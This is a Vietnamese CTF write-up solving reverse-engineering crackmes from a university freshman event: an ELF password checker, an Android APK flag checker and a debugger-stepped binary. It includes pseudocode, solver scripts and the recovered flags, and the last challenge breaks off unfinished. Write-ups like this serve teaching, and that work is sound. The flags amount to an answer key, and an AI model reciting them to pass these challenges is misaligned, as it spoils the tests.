# WannaGame Freshman 2026

### Date: 13/12/2026

Bài writeup của mình cho event CTF đầu tiên của mình tại UIT :>

Mình sẽ chỉ viết cho pwn và rev bởi vì trong team chỉ mình làm 2 mảng đó.

Và mình cũng sẽ chia ra 2 phần, phần 1 là phần mình làm ở event và phần 2 là lúc mình về nhà làm tiếp (gà quá nên trong event làm được có 4 bài <img src="./crying-praying.png" width="32" height="16"/>).

# I) Phần làm được ở event

# ========== Rev ==========

## hihihaha

**Challenge**: hihihihi, let's laugh out loud and get free points :)

**Author**: vtnam

---

Chúng ta được một file tar `hihihaha.tar`, `tar -xf` cho ta 1 cái ELF rất funny tên là `hihihaha`. `ghidra` time.

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined4 main(void)

{
  int iVar1;
  undefined4 uVar2;
  int local_14;
  undefined1 *local_10;
  
  local_10 = &stack0x00000004;
  setvbuf(_stdout,(char *)0x0,2,0);
  puts("Supported authentication methods:");
  puts("1. Hard-coded password");
  puts("2. A group of numbers");
  puts("3. String");
  printf("Enter your choice: ");
  iVar1 = __isoc99_scanf(&DAT_0804a19d,&local_14);
  if (iVar1 == 1) {
    getchar();
    if (local_14 == 1) {
      hardCode();
    }
    else if (local_14 == 2) {
      numberGroup(); <-------------------- // We'll start with this
    }
    else if (local_14 == 3) {
      string();
    }
    else {
      puts("Invalid choice!");
    }
    uVar2 = 0;
  }
  else {
    uVar2 = 1;
  }
  return uVar2;
}
```

Để vào phần `hardCode` xem thử.

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void hardCode(void)

{
  int iVar1;
  size_t sVar2;
  uint uVar3;
  char local_4c [68];
  
  puts("Enter the hard-coded password (option 1):");
  read_line(local_4c,0x40);
  iVar1 = strcmp(local_4c,"Hello WanaW1n"); <------------------ // Main logic here
  if (iVar1 == 0) {
    puts("Congratulation! You got the hard-coded password!");
    sVar2 = strlen(local_4c);
    uVar3 = mix_hash((int)local_4c,sVar2);
    reveal(0x804a008,0xd,uVar3,1);
  }
  else {
    puts("Sorry, wrong password. Try again!");
  }
  return;
}
```

Có vẻ như bài này theo dạng hỏi-đáp, 2 cái `mix_hash` + `reveal` khiến mình bỏ qua tư tưởng skip phần hỏi-đáp và lấy thẳng flag. Thôi chắc làm theo ý muốn của họ vậy...

Cái này nó test `userInput == "Hello WanaW1n"`, nên ta chỉ cần copy cái string `Hello WanaW1n` thôi là được phần đầu tiên (ban đầu mình ghi Wan***n***aW1n thay vì Ctrl C Ctrl V nên nó cứ báo lỗi :))) ).

```sh
$ ./hihihaha
Supported authentication methods:
1. Hard-coded password
2. A group of numbers
3. String
Enter your choice: 1
Enter the hard-coded password (option 1):
Hello WanaW1n
Congratulation! You got the hard-coded password!
Your flag (part 1/3): W1{hihi_haha_
```

Tiếp đến phần `numberGroup`.

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void numberGroup(void)

{
  int iVar1;
  uint uVar2;
  uint local_30 [6];
  uint local_18;
  uint local_14;
  int local_10;
  
  puts("Enter your 6 numbers (separated by a space):");
  for (local_10 = 0; local_10 < 6; local_10 = local_10 + 1) {
    iVar1 = __isoc99_scanf(&DAT_0804a19d,local_30 + local_10);
    if (iVar1 != 1) {
      puts("Invalid input!");
      return;
    }
  }
                    // point of focus start
                                |
                                v
  if (((int)local_30[0] < 1) || (local_30[0] * local_30[0] != 0x31)) {
    puts("Wrong numbers. Try again!");
  }
  else if (local_30[1] == local_30[0] * 3 + 4) {
    for (local_14 = 2; (int)local_14 < 6; local_14 = local_14 + 1) {
      if ((local_14 & 1) == 0) {
        local_18 = local_30[local_14 - 1] + local_30[local_14 - 2] * 2;
      }
      else {
        local_18 = (local_30[local_14 - 1] ^ local_30[local_14 - 2]) * 3;
      }
      if (local_18 != local_30[local_14]) {
        puts("Wrong numbers. Try again!");
        return;
      }
    }
    puts("Congratulation! You found the group of numbers!");
    uVar2 = mix_hash((int)local_30,0x18);
    reveal(0x804a018,0xe,uVar2,2);
  }
                                ^
                                |
                      // point of focus end
  else {
    puts("Wrong numbers. Try again!");
  }
  return;
}
```

6 số, với số đầu kiểm điều kiện `num[0] >= 1 && num[0] * num[0] == 49`, không cần bấm casio cũng biết `num[0] = 7`.

Số tiếp theo thì cũng đơn giản: `num[1] = num[0] * 3 + 4` => `num[1] = 25`.

Rồi từ số sau trở đi, ta có điều kiện như sau:

```
Nếu num[i] chẵn:
    num[i] = num[i - 1] + num[i - 2] * 2
Còn lại:
    num[i] = (num[i - 1] ^ num[i - 2]) * 3
```

Từ đó chỉ cần viết lại trong python:

```py
num = [7, 25]
for i in range(2, 6):
    if i & 1:
        num.append((num[i - 1] ^ num[i - 2]) * 3)
    else:
        num.append(num[i - 1] + num[i - 2] * 2)
for i in num:
    print(i, end=' ')
```

Và copy output ném vào phần 2.

```sh
$ ./hihihaha
Supported authentication methods:
1. Hard-coded password
2. A group of numbers
3. String
Enter your choice: 2
Enter your 6 numbers (separated by a space):
7 25 39 186 264 1302
Congratulation! You found the group of numbers!
Your flag (part 2/3): you_solved_it_
```

Ok đến phần cuối đó là `string`.

```c
/* WARNING: Function: __x86.get_pc_thunk.bx replaced with injection: get_pc_thunk_bx */

void string(void)

{
  size_t sVar1;
  uint uVar2;
  byte local_51 [64];
  char local_11;
  int local_10;
  
  puts("Enter your string:");
  read_line((char *)local_51,0x40);
  sVar1 = strlen((char *)local_51);
  if (sVar1 == 0x18) {
    for (local_10 = 0; local_10 < 0x18; local_10 = local_10 + 1) {
      local_11 = (local_51[local_10] ^ 0x2f) - 0x11; <------------------ // Right here
      if (local_11 != arr_u[local_10]) {
        puts("Wrong string. Try again!");
        return;
      }
    }
    puts("Congratulation! You found the valid string!");
    sVar1 = strlen((char *)local_51);
    uVar2 = mix_hash((int)local_51,sVar1);
    reveal(0x804a028,0x1c,uVar2,3);
  }
  else {
    puts("Wrong string. Try again!");
  }
  return;
}
```

Nó là `(userInput[index] ^ 47) - 17 == arr_u[index]` => `userInput[index] == (arr_u[index] + 17) ^ 47`.

Ok now wtf is `arr_u`? Double-clicking nó cho ta thấy nó cũng chỉ là một đoạn string mà thôi.

![son](./hihihaha_wtf-is-arr-u.png)

Chọn hết đoạn đó -> Copy Special... -> Byte String rồi ném vào python để tính ngược lại.

(Ban đầu mình không biết cách copy nên ghi tay hết từng cái hex... don't be like me)

```py
arr_u = [0x45, 0x2f, 0x49, 0xfe, 0x33, 0x30, 0x2f, 0x47, 0xfe, 0x36, 0x2f, 0x47, 0xfe, 0x4a, 0x2f, 0xfe, 0x4c, 0x39, 0x48, 0xfe, 0x30, 0x2f, 0x47, 0xfd]
for i in arr_u:
    print(chr((i + 17) ^ 47), end='')
```

Rồi ném hết output v- wait what.

```sh
$ ./hihihaha
Supported authentication methods:
1. Hard-coded password
2. A group of numbers
3. String
Enter your choice: 3
Enter your string:
youĠknowĠhowĠtoĠrevĠnowġ
Wrong string. Try again!
```

Ký tự lỗi? Check `ord('Ġ')` và `ord('ġ')` ta thấy được nó cách nhau có 1 đơn vị. 

Xem qua ASCII mình thử `you.know.how.to.rev.now/`, `you-know-how-to-rev-now.` rồi tới `you know how to rev now!` mới được.

```sh
$ ./hihihaha
Supported authentication methods:
1. Hard-coded password
2. A group of numbers
3. String
Enter your choice: 3
Enter your string:
you know how to rev now!
Congratulation! You found the valid string!
Your flag (part 3/3): do_you_find_reverse_funny??}
```

Full flag: `W1{hihi_haha_you_solved_it_do_you_find_reverse_funny??}`

### Trivia

Bài đầu tiên mình làm được sau 4 tiếng ngồi ngáo ngơ cố gắng giải pwn...

## hackvohantienBIDV

**Challenge**: can you help me reverse this apk file ?

**Author**: vtnam

---

Một file tar `hackvohantienbidv.tar`, khi `tar -xf` ta được `hackvohantienBIDV.apk`, giờ ta thử `jadx-gui` để đọc source code của nó.

Trong mấy bài có apk, mình thấy có 2 file này là quan trọng nhất.

![oh yea](./hackvohantienBIDV_important-shit.png)

Xem thử file `AndroidManifest.xml`.

```java
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    android:versionCode="1"
    android:versionName="1.0"
    package="com.ctf.easyapk">
    <uses-sdk
        android:minSdkVersion="24"
        android:targetSdkVersion="34"/>
    <application
        android:label="@string/app_name"
        android:allowBackup="false">
        <activity
            android:name="com.ctf.easyapk.MainActivity" <------------------ // Here!!!
            android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
    </application>
</manifest>
```

Đi theo `MainActivity`.

```java
package com.ctf.easyapk;

import android.app.Activity;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;

/* JADX INFO: loaded from: classes.dex */
public class MainActivity extends Activity implements View.OnClickListener {
    private EditText input;
    private TextView result;

    @Override // android.view.View.OnClickListener
    public void onClick(View view) {
        boolean zCheck = Checker.check(this, this.input.getText().toString().trim()); <------------------ // Here again!!!!
        TextView textView = this.result;
        if (zCheck) {
            textView.setText("Correct! Submit it :)");
            textView.setTextColor(-16742400);
        } else {
            textView.setText("Wrong flag, try again!");
            textView.setTextColor(-65536);
        }
    }

    @Override // android.app.Activity
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        LinearLayout linearLayout = new LinearLayout(this);
        linearLayout.setOrientation(1);
        linearLayout.setPadding(64, 128, 64, 64);
        TextView textView = new TextView(this);
        textView.setText("Flag Checker");
        textView.setTextSize(28.0f);
        linearLayout.addView(textView);
        EditText editText = new EditText(this);
        editText.setHint("W1{...}");
        editText.setSingleLine(true);
        this.input = editText;
        linearLayout.addView(editText);
        Button button = new Button(this);
        button.setText("Check");
        button.setOnClickListener(this);
        linearLayout.addView(button);
        TextView textView2 = new TextView(this);
        textView2.setTextSize(18.0f);
        this.result = textView2;
        linearLayout.addView(textView2);
        setContentView(linearLayout);
    }
}
```

Mấy cái trong `onCreate` là trong trường hợp chúng ta tải apk về mở trên điện thoại, không quan trọng, skip vào thẳng cái phần `Checker.check`.

```java
package com.ctf.easyapk;

import android.content.Context;
import android.util.Base64;

/* JADX INFO: loaded from: classes.dex */
public class Checker {
    private static final int[] ENC = {87, 8, 48, 88, 10, 2, 67, 1};
    private static final String KEY = "droid";

    public static boolean check(Context context, String str) {
        int length;
        if (!str.startsWith("W1{") || !str.endsWith("}") || (length = str.length()) != 21) {
            return false;
        }
        String strSubstring = str.substring(3, length - 1);
        return checkPart1(strSubstring.substring(0, 8)) && checkPart2(context, strSubstring.substring(8));
    }

    private static boolean checkPart1(String str) {
        for (int i = 0; i < str.length(); i++) {
            char cCharAt = str.charAt(i);
            String str2 = KEY;
            if ((cCharAt ^ str2.charAt(i % str2.length())) != ENC[i]) {
                return false;
            }
        }
        return true;
    }

    private static boolean checkPart2(Context context, String str) {
        return Base64.encodeToString(new StringBuilder(str).reverse().toString().getBytes(), 2).equals(context.getString(R.string.secret));
    }
```

Vậy trong `check` flag `W1{...}` sẽ được chia ra 2 phần: 0 -> 7 và 7 -> còn lại.

Phần 0 -> 7 chỉ đơn giản là `userInput[index] ^ KEY[index % KEY.length()] == ENC[index]`.

`a ^ b == c` => `c ^ b == a` nên ta chỉ đơn giản lấy `ENC[index] ^ KEY[index % KEY.length()]` là ra flag từ index 0 -> 7.

```py
ENC = [87, 8, 48, 88, 10, 2, 67, 1]
KEY = "droid"

for i in range(0, 8):
    print(chr(ENC[i] ^ ord(KEY[i % len(KEY)])), end='')
```

Ta có được `W1{3z_1nf1n...}`.

Phần thứ 2 thì ta thấy nó Base64-ed `userInput.reverse()` và so sánh với một string `secret`. Như mình đã nhắc đến ở trên tất cả strings có thể được tìm thấy trong file `strings.xml`.

```java
<?xml version="1.0" encoding="utf-8"?>
<resources>
    <string name="app_name">Flag Checker</string>
    <string name="secret">eTNuMG1fM3Qx</string>
    <string name="flag">W1{th1s_1s_n0t_th3_fl4g_l0l}</string>
</resources>
```

Nhìn thấy cái flag kia là bịp bợm rồi (dù lúc thi mình có thử submit... (bởi vì mấy anh nói là không bao giờ để fake flag vào (lied))).

Welp, có cái string `secret` rồi thì ta lên CyberChef thôi.

![yippee](./hackvohantienBIDV_second-part.png)

Ta có được `W1{3z_1nf1n1t3_m0n3y}`

And that's the flag!

### Trivia

Bài này mình khá bất ngờ khi trong event lúc đó chỉ có khoảng 4-5 solves bởi vì nó khá dễ.

## gdb is free bro !!

**Challenge**: do you know how to use gdb ?

**Author**: devobass, vtnam

---

Lần này do tác giả lười quá nên không có file tar gì hết mà là một file ELF `main`. Thẳng vào `ghidra`.

```c
undefined8 main(void)

{
  int iVar1;
  char local_48 [60];
  undefined4 local_c;
  
  local_c = 0;
  printf("Your flag is: ");
  __isoc99_scanf(&DAT_00102087,local_48);
  while( true ) {
    iVar1 = compare(0x102010,local_48);
    if (iVar1 == 0) break;
    puts("WRONG!");
    printf("Your flag is: ");
    __isoc99_scanf(&DAT_00102087,local_48);
  }
  puts("Correct!");
  return 0;
}
```

Lại là một bài compare, let's see the logic inside `compare`.

```c
undefined4 compare(long param_1,char *param_2)

{
  size_t sVar1;
  undefined8 uVar2;
  ulong local_28;
  undefined4 local_c;
  
  sVar1 = strlen(param_2);
  if (sVar1 == 0x33) {
    for (local_28 = 0; local_28 < 0x34; local_28 = local_28 + 1) {
      uVar2 = decrypt_at_offset(param_1,local_28);
      if ((char)uVar2 != param_2[local_28]) {
        return 1;
      }
    }
    local_c = 0;
  }
  else {
    local_c = 1;
  }
  return local_c;
}
```

Vào tiếp `decrypt_at_offset`.

```c
undefined8 decrypt_at_offset(long param_1,ulong param_2)

{
  byte bVar1;
  byte bVar2;
  uint uVar3;
  uint local_44;
  ulong local_40;
  byte local_33;
  byte local_32;
  byte local_31 [8];
  byte local_29;
  uint local_28 [3];
  byte local_1c;
  ulong local_18;
  long local_10;
  
  local_33 = 0;
  local_18 = param_2;
  local_10 = param_1;
  if (g_ready == 0) {
    boot();
  }
  st_init(local_28);
  local_32 = local_1c;
  for (local_40 = 0; local_40 <= local_18; local_40 = local_40 + 1) {
    for (local_44 = 0; local_44 < 9; local_44 = local_44 + 1) {
      bVar1 = st_next(local_28,local_40);
      local_31[local_44] = bVar1;
    }
    bVar1 = *(byte *)(local_10 + local_40);
    local_33 = (**(code **)(DISPATCH + (ulong)(local_29 & 1 | (g_noise & 1) << 1) * 8))
                         (bVar1,local_31,local_32,bVar1);
    g_sink = g_sink + (((uint)local_31[0] + (uint)local_31[1]) - (uint)(local_31[0] ^ local_31[1]))
                      + (uint)(local_31[0] & local_31[1]) * -2;
    if (g_noise != 0) {
      bVar2 = encrypt_flag(local_40);
      g_sink = g_sink + (uint)bVar2;
      uVar3 = keystream_generator((int *)local_28,(int)local_40);
      g_sink = g_sink + (uVar3 & 0xff);
      local_33 = bVar1 ^ 0x5c ^ local_31[0];
    }
    if ((g_tick & 1) == 0) {
      local_33 = (**(code **)(JUNKTAB + (local_40 & 3) * 8))(bVar1,local_31,local_32,bVar1);
      local_32 = local_33 + 0x3d;
    }
    else {
      uVar3 = rotl8(bVar1,3);
      local_32 = local_33 ^ (byte)uVar3;
    }
  }
  return CONCAT71((int7)(local_40 >> 8),local_33);
}
```

Woaw... để phân tích cái logic trong hàm này sẽ mất nhiều thời gian hơn phân tích `compare` bởi vì nếu bạn nhìn kĩ thì sẽ thấy:

```c
undefined4 compare(long param_1,char *param_2)

{
  size_t sVar1;
  undefined8 uVar2;
  ulong local_28;
  undefined4 local_c;
  
  sVar1 = strlen(param_2);
  if (sVar1 == 0x33) { <------------------ // sVar1 == strlen(userInput) == 51
    for (local_28 = 0; local_28 < 0x34; local_28 = local_28 + 1) { <--- // Chạy từ 0 -> 51 (nghĩa là độ dài 52), 100% là do đếm cả \0 ở cuối
      uVar2 = decrypt_at_offset(param_1,local_28);
      if ((char)uVar2 != param_2[local_28]) { <------------------ // Logic here!!!!
        return 1;
      }
    }
    local_c = 0;
  }
  else {
    local_c = 1;
  }
  return local_c;
}
```

Logic của nó chỉ là `decryptedFlag[index] == userInput[index]`

Theo như tên của đề bài, ta có thể check được từng char của `decryptedFlag` qua `gdb` (hay cái cooler gdb đó là `pwndbg`).

Trước hết, setup một cái script để tạo ra flag 51 char để test, mình sẽ dùng python.

```py
flag = 'W1{'
flag += 'A' * (51 - len(flag) - 1)
flag += '}'
print(flag)
```

Alrighty then, giờ đặt breakpoint ở đoạn `if ((char)uVar2 != param_2[local_28])` và test thôi, mình sẽ skip mấy cái không cần thiết do cái này khá dài.

```sh
$ pwndbg main
[sync] init
[sync] 18 commands added
pwndbg: loaded 200 pwndbg commands. Type pwndbg [filter] for a list.
pwndbg: created 12 GDB functions (can be used with print/break). Type help function to see them.
Reading symbols from main...
------- tip of the day (disable with set show-tips off) -------
Use nextcall, nextret, nextjmp or nextsyscall to advance execution to the next call/ret/jump/syscall instruction
pwndbg> start
Temporary breakpoint 1 at 0x1bb8
Downloading separate debug info for system-supplied DSO at 0x7ffff7fc4000
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/usr/lib/x86_64-linux-gnu/libthread_db.so.1".

...

pwndbg> disass compare
Dump of assembler code for function compare:
   0x0000555555555b20 <+0>:     push   rbp
   0x0000555555555b21 <+1>:     mov    rbp,rsp
   0x0000555555555b24 <+4>:     sub    rsp,0x30
   0x0000555555555b28 <+8>:     mov    QWORD PTR [rbp-0x10],rdi
   0x0000555555555b2c <+12>:    mov    QWORD PTR [rbp-0x18],rsi
   0x0000555555555b30 <+16>:    mov    rdi,QWORD PTR [rbp-0x18]
   0x0000555555555b34 <+20>:    call   0x555555555040 <strlen@plt>
   0x0000555555555b39 <+25>:    cmp    rax,0x33
   0x0000555555555b3d <+29>:    je     0x555555555b48 <compare+40>
   0x0000555555555b3f <+31>:    mov    DWORD PTR [rbp-0x4],0x1
   0x0000555555555b46 <+38>:    jmp    0x555555555ba1 <compare+129>
   0x0000555555555b48 <+40>:    mov    QWORD PTR [rbp-0x20],0x0
   0x0000555555555b50 <+48>:    cmp    QWORD PTR [rbp-0x20],0x34
   0x0000555555555b55 <+53>:    jae    0x555555555b9a <compare+122>
   0x0000555555555b57 <+55>:    mov    rdi,QWORD PTR [rbp-0x10]
   0x0000555555555b5b <+59>:    mov    rsi,QWORD PTR [rbp-0x20]
   0x0000555555555b5f <+63>:    call   0x555555555170 <decrypt_at_offset>
   0x0000555555555b64 <+68>:    mov    BYTE PTR [rbp-0x21],al
   0x0000555555555b67 <+71>:    mov    rax,QWORD PTR [rbp-0x18]
   0x0000555555555b6b <+75>:    mov    rcx,QWORD PTR [rbp-0x20]
   0x0000555555555b6f <+79>:    mov    al,BYTE PTR [rax+rcx*1]
   0x0000555555555b72 <+82>:    mov    BYTE PTR [rbp-0x22],al
   0x0000555555555b75 <+85>:    movzx  eax,BYTE PTR [rbp-0x21]
   0x0000555555555b79 <+89>:    movzx  ecx,BYTE PTR [rbp-0x22]
   0x0000555555555b7d <+93>:    cmp    eax,ecx <------------------------- # Phần if (decryptedFlag[index] == userInput[index])
   0x0000555555555b7f <+95>:    je     0x555555555b8a <compare+106>
   0x0000555555555b81 <+97>:    mov    DWORD PTR [rbp-0x4],0x1
   0x0000555555555b88 <+104>:   jmp    0x555555555ba1 <compare+129>
   0x0000555555555b8a <+106>:   jmp    0x555555555b8c <compare+108>
   0x0000555555555b8c <+108>:   mov    rax,QWORD PTR [rbp-0x20]
   0x0000555555555b90 <+112>:   add    rax,0x1
   0x0000555555555b94 <+116>:   mov    QWORD PTR [rbp-0x20],rax
   0x0000555555555b98 <+120>:   jmp    0x555555555b50 <compare+48>
   0x0000555555555b9a <+122>:   mov    DWORD PTR [rbp-0x4],0x0
   0x0000555555555ba1 <+129>:   mov    eax,DWORD PTR [rbp-0x4]
   0x0000555555555ba4 <+132>:   add    rsp,0x30
   0x0000555555555ba8 <+136>:   pop    rbp
   0x0000555555555ba9 <+137>:   ret
End of assembler dump.
pwndbg> b *0x0000555555555b7d <------------------------------------------ # Vì vậy mình đặt breakpoint ở đó
Breakpoint 2 at 0x555555555b7d
pwndbg> r
[sync] exit, sync finished
Starting program: /home/redlotus/wannagame/rev/wtf/main
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/usr/lib/x86_64-linux-gnu/libthread_db.so.1".
Your flag is: W1{AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA} <------ # Để vào flag được tạo ra

Breakpoint 2, 0x0000555555555b7d in compare ()

...

──────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────
   0x555555555b72 <compare+82>     mov    byte ptr [rbp - 0x22], al
   0x555555555b75 <compare+85>     movzx  eax, byte ptr [rbp - 0x21]
   0x555555555b79 <compare+89>     movzx  ecx, byte ptr [rbp - 0x22]
b► 0x555555555b7d <compare+93>     cmp    eax, ecx                       0x57 - 0x57     EFLAGS => 0x246 [ cf PF af ZF sf IF df of iopl:00 ac ]
                                                                              ^
                                                                              |
                                                                        # Kiểm index 0

   0x555555555b7f <compare+95>   ✔ je     compare+106                 <compare+106>
    ↓
   0x555555555b8a <compare+106>    jmp    compare+108                 <compare+108>
    ↓
   0x555555555b8c <compare+108>    mov    rax, qword ptr [rbp - 0x20]     RAX, [0x7fffffffd910] => 0
   0x555555555b90 <compare+112>    add    rax, 1                          RAX => 1 (0 + 1)
   0x555555555b94 <compare+116>    mov    qword ptr [rbp - 0x20], rax     [0x7fffffffd910] <= 1
   0x555555555b98 <compare+120>    jmp    compare+48                  <compare+48>
    ↓
   0x555555555b50 <compare+48>     cmp    qword ptr [rbp - 0x20], 0x34     0x1 - 0x34     EFLAGS => 0x293 [ CF pf AF zf SF IF df of iopl:00 ac ]

...

pwndbg> c
Continuing.

Breakpoint 2, 0x0000555555555b7d in compare ()

...

────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────
   0x555555555b72 <compare+82>     mov    byte ptr [rbp - 0x22], al
   0x555555555b75 <compare+85>     movzx  eax, byte ptr [rbp - 0x21]
   0x555555555b79 <compare+89>     movzx  ecx, byte ptr [rbp - 0x22]
b► 0x555555555b7d <compare+93>     cmp    eax, ecx                       0x31 - 0x31     EFLAGS => 0x246 [ cf PF af ZF sf IF df of iopl:00 ac ]
                                                                              ^
                                                                              |
                                                                        # Kiểm index 1

   0x555555555b7f <compare+95>   ✔ je     compare+106                 <compare+106>
    ↓
   0x555555555b8a <compare+106>    jmp    compare+108                 <compare+108>
    ↓
   0x555555555b8c <compare+108>    mov    rax, qword ptr [rbp - 0x20]     RAX, [0x7fffffffd910] => 1
   0x555555555b90 <compare+112>    add    rax, 1                          RAX => 2 (1 + 1)
   0x555555555b94 <compare+116>    mov    qword ptr [rbp - 0x20], rax     [0x7fffffffd910] <= 2
   0x555555555b98 <compare+120>    jmp    compare+48                  <compare+48>
    ↓
   0x555555555b50 <compare+48>     cmp    qword ptr [rbp - 0x20], 0x34     0x2 - 0x34     EFLAGS => 0x293 [ CF pf AF zf SF IF df of iopl:00 ac ]

...

pwndbg> c
Continuing.

Breakpoint 2, 0x0000555555555b7d in compare ()

...

────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────
   0x555555555b72 <compare+82>     mov    byte ptr [rbp - 0x22], al
   0x555555555b75 <compare+85>     movzx  eax, byte ptr [rbp - 0x21]
   0x555555555b79 <compare+89>     movzx  ecx, byte ptr [rbp - 0x22]
b► 0x555555555b7d <compare+93>     cmp    eax, ecx                       0x7b - 0x7b     EFLAGS => 0x246 [ cf PF af ZF sf IF df of iopl:00 ac ]
                                                                              ^
                                                                              |
                                                                        # Kiểm index 2

   0x555555555b7f <compare+95>   ✔ je     compare+106                 <compare+106>
    ↓
   0x555555555b8a <compare+106>    jmp    compare+108                 <compare+108>
    ↓
   0x555555555b8c <compare+108>    mov    rax, qword ptr [rbp - 0x20]     RAX, [0x7fffffffd910] => 2
   0x555555555b90 <compare+112>    add    rax, 1                          RAX => 3 (2 + 1)
   0x555555555b94 <compare+116>    mov    qword ptr [rbp - 0x20], rax     [0x7fffffffd910] <= 3
   0x555555555b98 <compare+120>    jmp    compare+48                  <compare+48>
    ↓
   0x555555555b50 <compare+48>     cmp    qword ptr [rbp - 0x20], 0x34     0x3 - 0x34     EFLAGS => 0x297 [ CF PF AF zf SF IF df of iopl:00 ac ]

...

pwndbg> c
Continuing.

Breakpoint 2, 0x0000555555555b7d in compare ()

...

────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]────────────────────────────────────────────────────
   0x555555555b72 <compare+82>     mov    byte ptr [rbp - 0x22], al
   0x555555555b75 <compare+85>     movzx  eax, byte ptr [rbp - 0x21]
   0x555555555b79 <compare+89>     movzx  ecx, byte ptr [rbp - 0x22]
b► 0x555555555b7d <compare+93>     cmp    eax, ecx                       0x67 - 0x41     EFLAGS => 0x202 [ cf pf af zf sf IF df of iopl:00 ac ]
                                                                              ^
                                                                              |
                                                                        # Kiểm index 3

   0x555555555b7f <compare+95>   ✘ je     compare+106                 <compare+106>

   0x555555555b81 <compare+97>     mov    dword ptr [rbp - 4], 1         [0x7fffffffd92c] <= 1
   0x555555555b88 <compare+104>    jmp    compare+129                 <compare+129>
    ↓
   0x555555555ba1 <compare+129>    mov    eax, dword ptr [rbp - 4]       EAX, [0x7fffffffd92c] => 1
   0x555555555ba4 <compare+132>    add    rsp, 0x30                      RSP => 0x7fffffffd930 (0x7fffffffd900 + 0x30)
   0x555555555ba8 <compare+136>    pop    rbp                            RBP => 0x7fffffffd980
   0x555555555ba9 <compare+137>    ret                                <main+63>
─────────────────────────────────────────────────────────────────[ STACK ]──────────────────────────────────────────────────────────────────

...

pwndbg> c
Continuing.
WRONG!
Your flag is:
```

Nó nói flag mình sai, do ký tự trong flag tại index 3 của mình là `0x41` (là `A`) mà nó cần `0x67` (là `g`). Từ đó được `W1{g??????????????????????????????????????????????}`

Đến đây cứ kiểm rồi thêm vào ký tự cần cho string flag trong script tạo flag, từ từ (<= 51 lần chạy :))) ) sẽ ra cái flag real.

Có vài phần mình tự đoán được, như đến `gd` thì đoán `gdb`, đến `fr` thì đoán `fr33` (do flag dùng 1337speak), đến `ah` thì đoán `ahrial` (random guy), ...

Rồi sau 30 phút sửa đi sửa lại ta được flag: `W1{gdb_1s_fr33_br0_n3v3r_r3ly_0n_ps3ud0c0d3_ahrial}`

### Note

Có lẽ nó sẽ tốt hơn nếu như mình tạo một script nối với `gdb` để automate phần cuối...

### Trivia

Tương tự như `hackvohantienBIDV`, mình cũng khá bất ngờ khi chỉ có 4-5 solves dù có vẻ nó... dễ hơn cả `Very_easy_bit_logic`?

## Very_easy_bit_logic

**Challenge**: In the kingdom of eternal night, love is not always TRUE. Sometimes, you just need to XOR the right heart.

**Author**: Kotoha

---

File tar `very_easy_bit_logic.tar` lần này sau khi `tar -xf` cho ta hẳn 2 file: `challenge` và `flag.txt`.

Cứ thấy flag trong tên là check vội luôn.

```
Giữa màn đêm bất tận, nàng là ánh trăng chẳng bao giờ tàn,

Đôi mắt đỏ tựa hồng ngọc, khiến trái tim ta chẳng thể bình an.

Nàng hỏi ta: "Ngươi có biết thế nào là chân ái?"

Ta đáp: "Là khi hai bit cùng 1, tình yêu mới thành AND..."

Nhưng tình yêu đâu chỉ có vậy, đôi khi cần một chút OR,

Chỉ cần một trong hai còn thương, hy vọng vẫn chưa phai mờ.

XOR là khi hai ta khác biệt, nhưng chẳng thể rời xa,

NOT đảo ngược cả thế giới, nhưng tình cảm dành cho nàng vẫn vậy mà.

Nàng ban cho ta một lời nguyền, khóa chặt trong từng byte,

Muốn chạm đến trái tim nàng, hãy giải mã những bit còn lại.

Đừng mong brute-force bằng tình yêu hay cầu nguyện dưới trăng,

Hãy tìm ra flag, hỡi kẻ phàm nhân, trước khi nàng biến ngươi thành tro tàn.

flag format: W1{...} 
```

<img src="./crying-praying.png" width="128" height="64"/>

Đáng lẽ nên `ghidra` sớm hơn.

```c
undefined8 main(void)

{
  char *pcVar1;
  size_t sVar2;
  undefined8 uVar3;
  long in_FS_OFFSET;
  char local_58 [72];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  puts("=== VERY EASY BIT LOGIC ===");
  printf("Guess the flag: ");
  pcVar1 = fgets(local_58,0x40,stdin);
  if (pcVar1 != (char *)0x0) {
    sVar2 = strcspn(local_58,"\n");
    local_58[sVar2] = '\0';
    uVar3 = verify_flag(local_58); <------------------ // Đi theo cái này
    if ((int)uVar3 == 0) {
      puts("Wrong flag! See you next time!");
    }
    else {
      puts("Flag is correct!");
    }
  }
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return 0;
}
```

Ta thấy được `verify_flag(userInput) != 0` khi đúng, vào trong hàm xem thử.

```c
undefined8 verify_flag(char *param_1)

{
  byte bVar1;
  size_t sVar2;
  undefined8 uVar3;
  ulong local_18;
  
  sVar2 = strlen(param_1);
  if (sVar2 == 0x1f) {
    for (local_18 = 0; local_18 < 0x1f; local_18 = local_18 + 1) {
      bVar1 = quantum_entropy_layer(param_1[local_18],(uint)local_18); <------------------ // Scary name
      if (bVar1 != ENCRYPTED_BLOB[local_18]) { <----------------- // hmm
        return 0;
      }
    }
    uVar3 = 1;
  }
  else {
    uVar3 = 0;
  }
  return uVar3;
}
```

`ENCRYPTED_BLOB` cũng như trong bài `hihihaha` là một cái string.

![slop blob](./hihihaha_not-very-encrypted.png)

